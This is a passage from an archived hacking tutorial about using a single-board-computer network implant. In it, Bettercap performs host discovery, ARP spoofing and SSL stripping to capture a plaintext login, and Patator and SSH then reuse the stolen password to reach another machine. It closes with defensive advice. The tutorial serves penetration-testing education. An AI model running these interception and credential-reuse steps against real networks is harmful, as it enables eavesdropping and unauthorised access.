â tcp-req-dump/tcp-req-dump           â /usr/local/share/bettercap/caplets/tcp-req-dump/tcp-req-dump.cap           â 413 B  â
â web-override/web-override           â /usr/local/share/bettercap/caplets/web-override/web-override.cap           â 254 B  â
âââââââââââââââââââââââââââââââââââââââ´âââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââ´âââââââââ
```

To quickly enumerate active hosts on the network, invoke the **[netmon](https://github.com/bettercap/caplets/blob/master/netmon.cap)** caplet with the **include** command.

```
10.#.#.#/24 > 10.#.#.##  Â»  include netmon

âââââââââââââââââ¬ââââââââââââââââââââ¬ââââââââââââââ¬âââââââââââââââââââââââââââââ¬ââââââââ¬âââââââââ¬âââââââââââ
â     IP â´      â        MAC        â    Name     â           Vendor           â Sent  â Recvd  â   Seen   â
âââââââââââââââââ¼ââââââââââââââââââââ¼ââââââââââââââ¼âââââââââââââââââââââââââââââ¼ââââââââ¼âââââââââ¼âââââââââââ¤
â 192.168.8.138 â XX:XX:XX:XX:XX:XX â eth0        â                            â 0 B   â 0 B    â 21:18:37 â
â 192.168.8.1   â XX:XX:XX:XX:XX:XX â gateway     â Mediabridge Products, LLC. â 19 kB â 8.6 kB â 21:18:37 â
â               â                   â             â                            â       â        â          â
â 192.168.8.179 â XX:XX:XX:XX:XX:XX â             â Sony Corporation           â 32 kB â 128 kB â 21:20:24 â
â 192.168.8.193 â XX:XX:XX:XX:XX:XX â Windows 10  â                            â 916 B â 1.3 kB â 21:20:20 â
âââââââââââââââââ´ââââââââââââââââââââ´ââââââââââââââ´âââââââââââââââââââââââââââââ´ââââââââ´âââââââââ´âââââââââââ

â 54 kB / â 433 kB / 4310 pkts
```

Alternatively, traffic transmitting between devices on the network can be sniffed by running the following six commands in order.

```
10.#.#.#/24 > 10.#.#.##  Â»  set http.proxy.sslstrip true
10.#.#.#/24 > 10.#.#.##  Â»  set arp.spoof.internal true
10.#.#.#/24 > 10.#.#.##  Â»  set net.sniff.verbose false
10.#.#.#/24 > 10.#.#.##  Â»  net.sniff on
10.#.#.#/24 > 10.#.#.##  Â»  http.proxy on
10.#.#.#/24 > 10.#.#.##  Â»  arp.spoof on
```

Bettercap will begin to display a ton of data transmitting over the network. In some cases, there may be servers and services running on the network that don't support HTTPS or use it by default. These are prime targets for tools like Bettercap.

Below is an example of a [POST request](https://null-byte.wonderhowto.com/how-to/stealthfully-sniff-wi-fi-activity-without-connecting-target-router-0183444/#jump-1findpostdata) made by a user authenticating to a media server running on one of the network devices.

```
POST /media_server/Users/authenticatebyname HTTP/1.1
Host: 192.168.8.183:8096
Accept-Encoding: gzip, deflate
X-media-Authorization: MediaBrowser Device="Firefox", DeviceId="TW96aWxsYS81LjAgKFdpbmRvd3MgTlQgMTAuMDsgV2luNjQ7IHg2NDsgcnY6NjYuMCkgR2Vja28vMjAxMDAxMDEgRmlyZWZveC82Ni4wfDE1NTUzMTE3NzE5Mjg1", Version="4.0.2.0"
Content-Length: 46
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:66.0) Gecko/20100101 Firefox/66.0
Referer: http://192.168.8.183:8096/web/index.html
Content-Type: application/json
Origin: http://192.168.8.183:8096
Accept: application/json
Accept-Language: en-US,en;q=0.5

{
  "Username": "tokyoneon",
  "Pw": "secure_password-321"
}
```

Bettercap displays the username and password data found in the login request. These credentials can be used to pivot to other devices on the network, for example, the previously discovered SSH server on 192.168.8.183. Now that the attacker has some sense of the target's preferred [username and password scheme](https://null-byte.wonderhowto.com/how-to/tutorial-password-profiling-with-cupp-0165951/), they can test the credentials against other services on the network.

```
root@orangepizero:~# cd /opt/patator/
root@orangepizero:/opt/patator# ./patator.py ssh_login host=192.168.8.183 port=22 user=tokyoneon password='secure_password-321' -t 1

INFO - code  size    time | candidate                          |   num | mesg
INFO - -----------------------------------------------------------------------------
INFO - 0     39     0.117 |                                    |     1 | SSH-2.0-OpenSSH_7.6p1 Ubuntu-4ubuntu0.3

INFO - Hits/Done/Skip/Fail/Size: 1/1/0/0/1, Avg: 0 r/s, Time: 0h 0m 1s
```

The Patator request didn't return an "Authentication failed" message this time. This is a pretty good indication the password is correct. The same username and password can be used to log into the SSH server for a [password reuse attack](https://null-byte.wonderhowto.com/how-to/hack-200-online-user-accounts-less-than-2-hours-from-sites-like-twitter-reddit-microsoft-0185818/).

```
root@orangepizero:/opt/patator# cd
root@orangepizero:~# ssh -p 22 tokyoneon@192.168.8.183

The authenticity of host '192.168.8.183 (192.168.8.183)' can't be established.
ECDSA key fingerprint is SHA256:3QmOhr8syz8l4HBWICG53DdVE2fStfHdO2Ri/nU4hBc.
Are you sure you want to continue connecting (yes/no)? yes

Welcome to Ubuntu 18.04.1 LTS (GNU/Linux 4.15.0-29-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

Last login: Mon Apr 15 07:27:14 2019 from 127.0.0.1

tokyoneon@ubuntu:~$
```

## How to Protect Yourself Against Network Implant Attacks

- **Enable HTTPS**: The media server on the network didn't support HTTPS. This allowed the attacker to observe the login credentials using Bettercap. The use of HTTPS and other encrypted protocols will go a long way in thwarting an attackers ability to compromise the network further.
- **Use Passwords Managers**: The attacker in this example was able to reuse the media server password on the SSH server. The use of a password manager would've helped prevent the attacker from gaining access to the Ubuntu machine. It's always a bad idea to reuse passwords across multiple online accounts, servers, and operating systems.
- **Disable DHCP**: This attack relies on the router issuing an IP address to the Orange Pi Zero when it's implanted. Without an IP address, [Tor](https://null-byte.wonderhowto.com/collection/tor/) won't be able to connect to the internet. This would hinder the attackers able to access the network remotely. Disabling DHCP will only create an obstacle for the attacker, however. It wouldn't be impossible to enumerate the IP address and netmask for a static connection. Furthermore, if the attacker is still in the area, they would be able to use the Orange Pi Zero's Wi-Fi hotspot to identify the IP and netmask scheme manually.
- **Be Alert**: Be mindful of the people and devices authenticated to the router you're connecting to. It also doesn't hurt to inspect devices physically attached to the router occasionally. This is especially important for router administrators operating in public areas like coffee shops, hospitals, and libraries. Public networks like these are prime targets for hackers looking to compromise as many people and services as possible.

Setting up the Orange Pi Zero and performing these attacks on my test networks was a lot of fun. I highly encourage readers to give this kind of attack a try and deploy cheap SBCs during pentesting engagements.

Until next time, you can follow me on Twitter [@tokyoneon_](https://x.com/tokyoneon_) and [GitHub](https://github.com/tokyoneon). And as always, leave a comment below or message me on Twitter if you have any questions.


> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/perform-network-based-attacks-with-sbc-implant-0196199/) before 2022 and is reproduced here for archival purposes.